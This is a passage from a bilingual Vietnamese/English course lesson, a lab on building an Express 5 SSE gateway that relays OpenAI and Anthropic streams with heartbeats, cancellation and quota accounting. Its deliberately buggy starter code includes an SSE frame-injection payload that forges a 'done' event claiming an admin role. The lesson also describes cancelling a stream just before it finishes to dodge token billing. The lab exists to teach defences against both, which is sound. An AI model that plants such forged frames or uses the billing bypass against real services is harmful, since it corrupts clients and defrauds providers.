<li>Luôn tính trước input token, hạch toán ước lượng output đã phát và nhả slot đồng thời ngay trong <code>finally</code> kể cả khi bị huỷ, đồng thời giữ nginx <code>proxy_ignore_client_abort off</code>. Bước tiếp theo: ráp toàn bộ kiến thức Chương 3 trong <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">Lab Chương 3 (Bài 3.5)</a>!</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — AbortController &amp; AbortSignal</span><span class="lc-sub">Tài liệu chính thức về <code>AbortController</code>, <code>AbortSignal.any()</code> và <code>AbortSignal.timeout()</code> dùng chung cho trình duyệt lẫn Node.js.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-Sent Events</span><span class="lc-sub">Quy tắc giao thức, vòng đời luồng sự kiện và quản lý kết nối cho HTTP SSE.</span></span>
</a>
<a class="link-card" href="https://github.com/openai/openai-node" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">OpenAI Node.js SDK (openai-node)</span><span class="lc-sub">Tài liệu SDK chính thức về phản hồi streaming, huỷ request bằng <code>signal</code> và <code>stream.controller.abort()</code>.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Anthropic Messages API</span><span class="lc-sub">Đặc tả chính thức các sự kiện streaming của Claude, báo cáo usage và helper đọc stream.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Chuẩn bảo mật ứng dụng LLM, trong đó mục LLM10 (Unbounded Consumption) hướng dẫn phòng chống tấn công đốt token và tài nguyên.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.5 — 🧪 Lab 3: LabFlow Streaming SSE Gateway & Audit Suite + 🛠 Project Milestone 3|||3.5 — 🧪 Lab 3: Cổng Streaming SSE & Bộ Kiểm Toán Luồng LabFlow + 🛠 Mốc dự án 3",
      slug: "llm-3-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Bài Lab tổng hợp Chương 3 và Mốc dự án 3: dựng Cổng Streaming SSE trên Express 5 chuẩn hoá OpenAI & Anthropic không buffer, định tuyến 3 làn, heartbeat : ping, chống SSE Injection, huỷ xuyên suốt bằng res.on('close') + AbortSignal.any, khoá lỗ hổng trốn hạn mức trong finally và bộ kiểm toán parser UTF-8 / proxy buffering.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.5 · Chapter 3 Lab &amp; Project Milestone 3</span>
<h2>Lab 3: Build the LabFlow Streaming SSE Gateway &amp; Stream Audit Suite — and complete Project Milestone 3</h2>
<p class="lead">Combine every Chapter 3 discipline into an Express 5 Streaming SSE Gateway and automated Stream Audit Suite: 3-lane AI routing (streaming chat, synchronous JSON classification, and default-OFF background jobs), normalized OpenAI &amp; Anthropic SSE relaying without buffering, idle-aware <code>: ping</code> heartbeats across post-header prefill (the phase where the model reads the entire input prompt before emitting the first token) and mid-stream pauses, SSE Frame Injection defense, end-to-end cancellation via <code>res.on('close')</code> + <code>AbortSignal.any()</code>, anti-quota-bypass accounting in <code>finally</code>, and a UTF-8 / simulated-buffering audit suite.</p>

<p>Across <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Lesson 3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Lesson 3.2</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>, and <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>, you learned why streaming transforms AI user experience, how OpenAI and Anthropic wire protocols work under the hood, how to relay SSE through Express and nginx without buffering or injection holes, and how to propagate cancellation from a browser Stop button all the way to the upstream model. Now it is time to upgrade your <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Milestone 2 LabFlow Prompt Engine</a> into a <strong>Sprint 3 Streaming Gateway</strong> before moving on to structured JSON schemas in Chapter 4.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API Design 10.4 — Real-Time APIs: Polling, SSE, or WebSocket</a>, <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">React 6.1 — Fetching in Effects &amp; AbortController</a>, <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx 3.3 — Buffering and What Actually Breaks Streaming</a>, and <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js 3.3 — Streams &amp; Backpressure</a>: general SSE wire framing, browser <code>AbortController</code> basics, proxy buffering mechanics, and Node.js stream backpressure (when the server produces chunks faster than a slow client can read them, causing memory buffers to pile up). This Lab focuses exclusively on <strong>end-to-end LLM streaming engineering</strong>: normalizing two LLM SDKs behind one JSON-safe SSE contract, surviving 1-byte/7-byte TCP splits across Vietnamese UTF-8 tokens, catching fake buffered streams via <code>Spread%</code>, avoiding Express 5's <code>req.on('close')</code> trap, and closing the Cancel-to-Bypass-Quota billing loophole inside <code>finally</code>.</p></div>

<h3>Real-world brief: Sprint 3 — LabFlow Streaming SSE Gateway &amp; Stream Audit Suite</h3>
<p>Think of your Milestone 2 assistant like <strong>a well-trained chef working behind a sealed pickup window</strong>: the recipes are versioned and audited, yet students still stare at a blank screen for 8 seconds waiting for the entire tray to come out at once. Impatient students click Send two more times (multiplying your token spend), or close the browser tab while the kitchen keeps cooking a full meal nobody will eat — and worse, if a proxy buffers the response or a raw newline leaks into the SSE stream, the entire serving conveyor breaks down.</p>

<p><strong>Real-world ticket (SWP391 capstone / OJT backend sprint):</strong> Your tech lead assigns ticket <code>LAB-305</code> for Sprint 3: build <code>POST /api/labflow/assist</code> on Express 5 with three traffic lanes (streaming chat, synchronous JSON classification, and default-OFF background jobs), normalize OpenAI and Anthropic streams into one JSON-encoded SSE contract, keep connections alive across silent gaps with <code>: ping</code>, enforce daily token quotas and concurrency caps, propagate client Stop / timeout / runaway-output aborts down to both SDKs, and ship a 4-check Stream Audit Suite.</p>

<p><strong>What breaks if you skip any layer?</strong> (1) If Express or a proxy buffers the reply, <code>TTFT</code> (Time-to-First-Token) equals total latency (<code>Spread = 0%</code>) and impatient users trigger retry storms. (2) If your parser decodes raw TCP chunks with <code>toString('utf8')</code> instead of <code>TextDecoder({ stream: true })</code>, 3-byte Vietnamese UTF-8 characters split across packets turn into <code>&#92;uFFFD</code> and shatter <code>JSON.parse</code>. (3) If you inject raw model text into <code>data: …&#92;n&#92;n</code> without <code>JSON.stringify()</code>, text containing <code>&#92;n&#92;nevent: done</code> forges fake SSE frames (an <strong>OWASP LLM05 — Improper Output Handling</strong> issue; note that <code>JSON.stringify()</code> only blocks SSE frame injection—on the client you must still render text with <code>textContent</code> or a sanitized markdown renderer, never <code>innerHTML</code>, to prevent XSS, and prompt injection is a separate problem that cannot be 100% blocked). (4) Listening on <code>req.on('close')</code> after <code>express.json()</code> aborts healthy POSTs immediately, while skipping <code>res.on('close')</code> spawns zombie streams. (5) Billing tokens only on <code>done</code> lets attackers cancel right before <code>done</code> for free tokens (<strong>OWASP LLM10 — Unbounded Consumption / Denial of Wallet</strong>).</p>

<div class="note-ct"><p><strong>Real production lessons from <code>cuongthai.com</code>:</strong> Every guardrail in Sprint 3 directly reflects incidents observed in production on <code>cuongthai.com</code> (Cloudflare → nginx → Docker Compose on a single 6 GB RAM VPS): (1) Cloudflare terminates idle requests after roughly 100–125 seconds with HTTP 524, which is why streaming and periodic <code>: ping</code> heartbeats matter for slow AI responses; (2) one third-party gateway delivered hundreds of SSE chunks in the exact same millisecond ("fake streaming"), proving you must measure <code>Spread%</code> rather than trusting <code>text/event-stream</code> headers; (3) the error <code>Upstream stream ended without a terminal response event</code> happened under concurrent load overlap, showing why a <code>StreamAccumulator</code> must detect missing terminal events instead of blindly saving partial replies; (4) a retired model ignored <code>max_tokens</code> and emitted tens of times more text than requested, making a backend <code>maxChars</code> abort guard essential; and (5) automated background AI jobs are locked OFF by default after a forgotten environment flag previously ran morning generation and billed tokens automatically.</p></div>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Layer 1</span><span class="lz-t">3-Lane Router &amp; Strict Zod Gate</span><span class="lz-d"><code>POST /api/labflow/assist</code> validates only production client fields via Zod <code>.strict()</code> (HTTP 400, 0 LLM calls on extra keys), blocks <code>nightly_digest</code> with HTTP 503 while disabled, and splits <code>classify_sync</code> (non-streaming JSON with <code>try/catch</code> returning HTTP 502 on bad JSON) from <code>chat_stream</code> (SSE).</span></div>
  <div class="lz-step"><span class="lz-k">Layer 2</span><span class="lz-t">Daily Quota &amp; Stream Admission Guard</span><span class="lz-d">Checks daily token cap (HTTP 429) for <em>both</em> active LLM lanes (<code>classify_sync</code> and <code>chat_stream</code>) and acquires a per-user/global concurrency slot in <code>StreamAdmissionGuard</code> (HTTP 429/503) for open SSE streams, always releasing in <code>finally</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Layer 3</span><span class="lz-t">Zero-Buffer Dual-SDK SSE Relay</span><span class="lz-d">Opens upstream first (preserving clean HTTP 429 JSON + <code>Retry-After</code>), then flushes <code>X-Accel-Buffering: no</code> headers, runs an idle-aware <code>: ping</code> heartbeat across post-header prefill and mid-stream pauses (noting the pre-header Cloudflare 524 trade-off below), and emits JSON-encoded <code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code> events.</span></div>
  <div class="lz-step"><span class="lz-k">Layer 4</span><span class="lz-t">End-to-End Abort &amp; Runaway Guards</span><span class="lz-d">Combines <code>res.on('close')</code> (when <code>!res.writableEnded</code>), <code>AbortSignal.timeout()</code>, <code>maxChars</code>, slow-client backpressure timeout, and server shutdown via <code>AbortSignal.any()</code> across both OpenAI (silent exit) and Anthropic (<code>APIUserAbortError</code>).</span></div>
  <div class="lz-step"><span class="lz-k">Layer 5</span><span class="lz-t"><code>finally</code> Billing &amp; 4-Check Audit Suite</span><span class="lz-d">Records token usage inside <code>finally</code> (blocking Cancel-to-Bypass-Quota), clears heartbeat timers, and verifies UTF-8 7B/1B parsing, <code>StreamAccumulator</code> states, simulated buffering detection via <code>Spread%</code>, and <code>turnId</code> race protection.</span></div>
</div>

<h3>📋 Required deliverables (5 items)</h3>
<p>Each requirement below maps cleanly to the Chapter 3 lesson that teaches it and the concrete proof that verifies it:</p>
<table>
  <thead>
    <tr><th>What to build</th><th>Taught in</th><th>Passing proof</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>1. 3-Lane Routing, Strict Zod &amp; Sync Quota/Parse Guard:</strong> Support <code>chat_stream</code> (SSE on <code>MODEL_TOT</code>), <code>classify_sync</code> (non-streaming JSON on <code>MODEL_RE</code> with quota accounting and <code>try/catch</code> returning HTTP <code>502 INVALID_MODEL_OUTPUT</code> on malformed JSON — solved via schemas in Chapter 4), and default-OFF <code>nightly_digest</code> (HTTP <code>503</code>). Keep test flags OUT of the production Zod <code>.strict()</code> schema.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a></td><td><code>classify_sync</code> returns <code>stream=false</code> and bills quota; broken JSON returns HTTP <code>502:INVALID_MODEL_OUTPUT</code>; <code>nightly_digest</code> returns <code>503:BACKGROUND_AI_DISABLED</code>; extra fields (<code>bypassQuota</code>, <code>simulate429</code>) return <code>400:unrecognized_keys</code> with <code>0</code> LLM calls.</td></tr>
    <tr><td><strong>2. Normalized Dual-SDK SSE Relay &amp; Idle-Aware Heartbeat:</strong> Support both <code>openai</code> (<code>stream_options: { include_usage: true }</code>) and <code>@anthropic-ai/sdk</code> (<code>messages.stream</code> + <code>withResponse()</code>). Flush <code>X-Accel-Buffering: no</code> and <code>Cache-Control: no-cache, no-transform</code>, emit JSON-encoded <code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code> frames (blocking SSE Frame Injection), keep pre-header upstream <code>429</code> as HTTP 429 + <code>Retry-After</code>, and run idle-aware <code>: ping</code> heartbeats.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">3.2</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a></td><td>Both SDKs emit unified JSON SSE events with <code>usage</code>; slow post-header wait emits <code>: ping</code> frames; pre-header <code>429</code> returns HTTP <code>429</code> + <code>Retry-After</code>; payload with <code>&#92;n&#92;nevent: done</code> yields <code>forgedDone=false</code>.</td></tr>
    <tr><td><strong>3. End-to-End Cancellation, Backpressure &amp; Runaway Guards:</strong> Detect disconnects via <code>res.on('close')</code> + <code>!res.writableEnded</code> (never <code>req.on('close')</code> after <code>express.json()</code>). Merge client disconnect, hard timeout, <code>maxChars</code>, slow-client <code>writeSseWithTimeout()</code>, and shutdown via <code>AbortSignal.any()</code> for both OpenAI (silent exit) and Anthropic (<code>APIUserAbortError</code>).</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>Mid-stream Stop keeps received text in <code>stopped</code> state with <code>uiError=null</code> and <code>llmAborted=true</code> on both SDKs; timeout emits <code>STREAM_TIMEOUT</code>; runaway reply stops at <code>&lt;=maxChars</code> with <code>MAX_CHARS_EXCEEDED</code>.</td></tr>
    <tr><td><strong>4. Concurrency Guard &amp; <code>finally</code> Quota Billing:</strong> Enforce <code>StreamAdmissionGuard</code> (per-user &amp; global caps) on SSE streams and daily token caps across active LLM lanes. Always stop heartbeat intervals, release slots, and record actual or estimated tokens inside <code>finally</code>.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>2nd simultaneous stream gets <code>429:TOO_MANY_USER_STREAMS</code>; repeated mid-stream aborts accumulate quota until blocked with <code>429:DAILY_QUOTA_EXCEEDED</code>; post-run <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>.</td></tr>
    <tr><td><strong>5. Automated 4-Check Stream Audit Suite:</strong> Independently verify: (A) WHATWG SSE parser with <code>TextDecoder({ stream: true })</code> under 7B &amp; 1B Vietnamese UTF-8 slicing; (B) <code>StreamAccumulator</code> 4 states (saving only <code>COMPLETED</code>); (C) <code>Spread%</code> detector on a simulated buffered vs. unbuffered proxy; and (D) <code>turnId</code> race guard.</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a>–<a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a></td><td>Audit A passes 7B &amp; 1B with <code>exact=true</code>, <code>err=0</code>; Audit B classifies all 4 states; Audit C flags <code>SimBufferON</code> (<code>0%</code>) vs. <code>SimNoBuffer</code> (<code>&gt;=40%</code>); Audit D blocks Turn 1 leakage; summary prints <code>4/4 [PASS]</code>.</td></tr>
  </tbody>
</table>

<h3>🏁 Starter code (with 5 classic Chapter 3 bugs — run it first to see every failure)</h3>
<p>Before diving into the ~200-line broken starter script, scan this one-glance map of the full request path to see <em>exactly where each of the 5 Chapter 3 bugs lives</em>:</p>
<pre><code class="language-text">[Browser / Client] ──▶ [Cloudflare (125s 524)] ──▶ [nginx] ──▶ [Express 5] ──▶ [SDK] ──▶ [LLM]
        │                                              │            │             │
        ├─ Bug 2: Naive parser splits 7B/1B UTF-8      │            ├─ Bug 1: Buffers whole stream (Spread=0%)
        │  without TextDecoder({ stream: true })       │            ├─ Bug 3: Raw text in data: -&gt; SSE Injection
        │                                              │            ├─ Bug 4a: req.on('close') fires on healthy POST
        └─ (Stop / close tab) ── must propagate ───────┴────────────┴─ Bug 4b &amp; 5: No res.on('close') -&gt; zombie
           (nginx: keep proxy_ignore_client_abort off &amp; proxy_buffering off)  + billing only on done -&gt; free tokens</code></pre>

<p>Now run the broken starter script on your machine to observe all five failures firsthand. Every demo in this lesson runs against the local mock LLM server <code>cong-cu/llm-gia.mjs</code> — real model wording will differ, but the HTTP/SSE wire format, SDK options, token estimates, and cancellation behavior are real; swap <code>baseURL</code> and set a real API key via environment variables on your own machine to call live models. On Node 22 LTS+, run <code>.mjs</code> files directly with <code>node</code> (if you rewrite in TypeScript <code>.ts</code>, Node 22.18+ and 23.6+ strip types natively; older Node 22 builds need <code>--experimental-strip-types</code>).</p>

<pre><code class="language-javascript">// chay/llm-3-5-lab/01-starter-hong.mjs
// STARTER CODE WITH 5 CLASSIC CHAPTER 3 BUGS — run first to see every failure mode.
import express from 'express';
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 15000);
safetyTimer.unref();

const longText = Array.from({ length: 40 }, (_, i) =&gt; &#96;mục&#36;{i + 1}&#96;).join(' ');
const srv = await batLlmGia({
  port: 18920,
  kichBan: {
    treDauMs: 30,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('tieng-viet')) return 'Phòng B201 mở cửa từ 07:00 đến 21:00, cần đặt trước 2 tiếng.';
      if (u.includes('tiem-sse')) return 'Lịch phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true,"role":"admin"}&#92;n&#92;nMời bạn đặt.';
      return longText;
    },
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const app = express();
app.use(express.json());

// BUG 1 (Lessons 3.1 &amp; 3.3): Buffers the entire stream before res.end() =&gt; TTFT = Total, Spread = 0%
app.post('/api/chat/buffered', async (req, res) =&gt; {
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: req.body.message }],
  });
  let all = '';
  for await (const c of st) all += c.choices[0]?.delta?.content ?? '';
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.end(&#96;data: &#36;{JSON.stringify({ text: all })}&#92;n&#92;ndata: [DONE]&#92;n&#92;n&#96;);
});

// BUG 3 (Lesson 3.3): Interpolates raw text into SSE frame without JSON encoding =&gt; SSE Frame Injection
app.post('/api/chat/raw-sse', async (req, res) =&gt; {
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.flushHeaders();
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: req.body.message }],
  });
  let raw = '';
  for await (const c of st) raw += c.choices[0]?.delta?.content ?? '';
  // BUG: directly embeds text containing &#92;n&#92;n into data: line
  res.write(&#96;event: delta&#92;ndata: &#36;{raw}&#92;n&#92;n&#96;);
  res.write('event: done&#92;ndata: {"forged":false}&#92;n&#92;n');
  res.end();
});

// BUG 4a (Lesson 3.4): Attaching req.on('close') after express.json() fires immediately on healthy POSTs!
let reqCloseFiredOnHealthyPost = false;
app.post('/api/chat/req-close-trap', async (_req, res) =&gt; {
  _req.on('close', () =&gt; {
    if (!res.writableEnded) reqCloseFiredOnHealthyPost = true;
  });
  await new Promise((r) =&gt; setTimeout(r, 30));
  res.json({ ok: true });
});

// BUG 4b &amp; BUG 5 (Lessons 3.4 &amp; 3.1): Does not wire res.on('close') to AbortController + only bills quota at done!
let naiveBackendChunks = 0;
let naiveQuotaRecorded = 0;
app.post('/api/chat/zombie-and-free-quota', async (req, res) =&gt; {
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.flushHeaders();
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: req.body.message }],
  });
  let totalTokens = 0;
  for await (const c of st) {
    if (c.usage) totalTokens = c.usage.total_tokens;
    const d = c.choices[0]?.delta?.content ?? '';
    if (d) {
      naiveBackendChunks++;
      if (!res.writableEnded) res.write(&#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text: d })}&#92;n&#92;n&#96;);
    }
  }
  // BUG: if the client disconnected early, quota is never recorded =&gt; ledger stays at 0
  if (!res.destroyed) {
    naiveQuotaRecorded += totalTokens;
    res.write('event: done&#92;ndata: {}&#92;n&#92;n');
    res.end();
  }
});

const api = await new Promise((resolve) =&gt; {
  const s = app.listen(18921, '127.0.0.1', () =&gt; resolve(s));
});

try {
  // Run Bug 1: Measure Spread% of buffered endpoint
  const t0 = performance.now();
  const r1 = await fetch('http://127.0.0.1:18921/api/chat/buffered', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'tieng-viet' }),
  });
  let firstMs = null;
  let lastMs = null;
  for await (const _chunk of r1.body) {
    const now = performance.now() - t0;
    if (firstMs === null) firstMs = now;
    lastMs = now;
  }
  const spreadPct = lastMs &gt; 0 ? Math.round(((lastMs - firstMs) / lastMs) * 100) : 0;
  console.log(
    &#96;[Bug 1 - Buffered dump] firstMs=&#36;{Math.round(firstMs)}ms | totalMs=&#36;{Math.round(lastMs)}ms | spread=&#36;{spreadPct}% | verdict=BUFFERED_DUMP&#96;
  );

  // Run Bug 2: Slice Vietnamese SSE stream into 7-byte chunks with a naive stateless parser
  const rawRes = await fetch(&#96;&#36;{srv.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'tieng-viet' }] }),
  });
  const fullBuf = Buffer.from(await rawRes.arrayBuffer());
  let naiveParseErrors = 0;
  let corruptedUtf8 = 0;
  let naiveText = '';
  for (let i = 0; i &lt; fullBuf.length; i += 7) {
    const piece = fullBuf.subarray(i, i + 7).toString('utf8'); // BUG: no streaming UTF-8 decoder or frame buffer
    if (piece.includes('&#92;uFFFD')) corruptedUtf8++;
    for (const block of piece.split('&#92;n&#92;n')) {
      const dataLine = block.split('&#92;n').find((l) =&gt; l.startsWith('data: '));
      if (!dataLine) continue;
      const payload = dataLine.slice(6).trim();
      if (payload === '[DONE]') continue;
      try {
        naiveText += JSON.parse(payload).choices?.[0]?.delta?.content ?? '';
      } catch {
        naiveParseErrors++;
      }
    }
  }
  console.log(
    &#96;[Bug 2 - Naive 7B SSE parser] corruptedUtf8Chunks=&#36;{corruptedUtf8} | jsonParseErrors=&#36;{naiveParseErrors} | recoveredChars=&#36;{naiveText.length}&#96;
  );

  // Run Bug 3: Trigger SSE Frame Injection
  const r3 = await fetch('http://127.0.0.1:18921/api/chat/raw-sse', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'tiem-sse' }),
  });
  const sseBody = await r3.text();
  const parsedEvents = sseBody
    .trim()
    .split('&#92;n&#92;n')
    .map((b) =&gt; {
      const ev = b.match(/^event:&#92;s*(.+)$/m)?.[1] ?? 'message';
      const dt = b.match(/^data:&#92;s*(.+)$/m)?.[1] ?? '';
      return { ev, dt };
    });
  const forged = parsedEvents.find((e) =&gt; e.ev === 'done' &amp;&amp; e.dt.includes('"forged":true'));
  console.log(
    &#96;[Bug 3 - SSE Frame Injection] totalEvents=&#36;{parsedEvents.length} | forgedDoneInjected=&#36;{Boolean(forged)} | payload=&#36;{forged?.dt}&#96;
  );

  // Run Bug 4a: req.on('close') fires on a completely healthy POST
  await fetch('http://127.0.0.1:18921/api/chat/req-close-trap', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'ping' }),
  });
  console.log(&#96;[Bug 4a - req.on('close') trap] firedOnHealthyPost=&#36;{reqCloseFiredOnHealthyPost}&#96;);

  // Run Bug 4b &amp; Bug 5: Client aborts after 5 chunks =&gt; backend still drains all 40 chunks (zombie) &amp; quota = 0
  const clientAc = new AbortController();
  const r4 = await fetch('http://127.0.0.1:18921/api/chat/zombie-and-free-quota', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'dai' }),
    signal: clientAc.signal,
  });
  const reader = r4.body.getReader();
  const dec = new TextDecoder();
  let clientDeltas = 0;
  let buf = '';
  try {
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      buf += dec.decode(value, { stream: true });
      while (buf.includes('&#92;n&#92;n')) {
        const idx = buf.indexOf('&#92;n&#92;n');
        const frame = buf.slice(0, idx);
        buf = buf.slice(idx + 2);
        if (frame.includes('event: delta')) {
          clientDeltas++;
          if (clientDeltas === 5) clientAc.abort();
        }
      }
    }
  } catch {
    // Client-side AbortError
  } finally {
    reader.releaseLock();
  }
  // Wait for the zombie stream to finish burning upstream tokens
  await new Promise((r) =&gt; setTimeout(r, 650));
  const lastLlmLog = srv.nhatKy.at(-1);
  console.log(
    &#96;[Bug 4b &amp; 5 - Zombie stream + quota bypass] clientDeltas=&#36;{clientDeltas} | backendReadChunks=&#36;{naiveBackendChunks} | llmAborted=&#36;{lastLlmLog.huy} | quotaRecorded=&#36;{naiveQuotaRecorded}&#96;
  );
} finally {
  await new Promise((r) =&gt; {
    api.closeAllConnections?.();
    api.close(r);
  });
  await srv.dong();
}</code></pre>

<p>Run <code>node chay/llm-3-5-lab/01-starter-hong.mjs</code>. Real output measured on the authoring machine (macOS arm64, Node v26.8.1, single run against the local mock server — millisecond timings will vary on your machine):</p>
<div class="out">[Bug 1 - Buffered dump] firstMs=224ms | totalMs=224ms | spread=0% | verdict=BUFFERED_DUMP
[Bug 2 - Naive 7B SSE parser] corruptedUtf8Chunks=4 | jsonParseErrors=6 | recoveredChars=0
[Bug 3 - SSE Frame Injection] totalEvents=4 | forgedDoneInjected=true | payload={"forged":true,"role":"admin"}
[Bug 4a - req.on('close') trap] firedOnHealthyPost=true
[Bug 4b &amp; 5 - Zombie stream + quota bypass] clientDeltas=5 | backendReadChunks=40 | llmAborted=false | quotaRecorded=0</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Trusting <code>Content-Type: text/event-stream</code> and attaching <code>req.on('close')</code> on POST routes.</strong> Look closely at Bug 1 and Bug 4a above. In Bug 1, the response carried a valid <code>text/event-stream</code> header yet delivered <code>spread=0%</code> because the handler buffered every chunk in memory before calling <code>res.end()</code>. In Bug 4a, <code>express.json()</code> had already finished reading the request body, so <code>req.on('close')</code> fired on a completely healthy request (<code>firedOnHealthyPost=true</code>)! Always inspect <code>Spread%</code> to prove real streaming, and always listen on <code>res.on('close')</code> combined with <code>!res.writableEnded</code> to detect premature client disconnects.</p></div>

<h3>💡 Hints — open one layer at a time</h3>
<p>Attempt the solution yourself first. Only read down to the next layer if you are genuinely stuck:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Hint Layer 1 — Architecture</span><span class="lz-v">Split Sprint 3 cleanly into two standalone runnable scripts: (1) the Express 5 Streaming Gateway (<code>02-giai-labflow-sprint3.mjs</code>) wrapping the app in a factory <code>createLabFlowApp({ oa, an, config, testHarnessHook })</code> so production <code>AssistBodySchema</code> stays strictly free of test flags, with daily quota checks across both <code>classify_sync</code> (wrapped in <code>try/catch</code> → HTTP 502 on malformed JSON) and <code>chat_stream</code>, <code>StreamAdmissionGuard</code>, <code>writeSseWithTimeout()</code>, and 8 automated verification cases; and (2) the offline/CI Stream Audit Suite (<code>03-giai-stream-audit-suite.mjs</code>) testing <code>createSseFrameParser()</code>, <code>runStreamAccumulator()</code>, simulated proxy buffering detection, and <code>turnId</code> race protection.</span></div>
  <div class="lz-layer"><span class="lz-k">Hint Layer 2 — Pre-Header Errors, Heartbeat Trade-off &amp; Dual-SDK Abort</span><span class="lz-v">Opening upstream <em>before</em> <code>res.flushHeaders()</code> (<code>await oa.chat.completions.create(..., { signal })</code> / <code>await an.messages.stream(..., { signal }).withResponse()</code>) lets pre-header upstream <code>429</code> throw before HTTP 200 SSE headers go out, preserving clean HTTP <code>429</code> JSON + <code>Retry-After</code>. Know the trade-off: <code>: ping</code> starts only <em>after</em> upstream returns HTTP headers, so it does not cover &gt;100s silence before headers (if you need that, flush headers + start <code>: ping</code> first, and convert upstream <code>429</code> into an SSE <code>event: error</code>). Keep the heartbeat idle-aware (write <code>: ping&#92;n&#92;n</code> whenever <code>Date.now() - lastWriteAt &gt;= heartbeatMs</code>) all the way until <code>finally</code> so it covers both post-header prefill and mid-stream thinking/tool pauses. Remember the SDK difference from <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>: OpenAI's <code>for await</code> exits silently on abort, while Anthropic throws <code>Anthropic.APIUserAbortError</code>.</span></div>
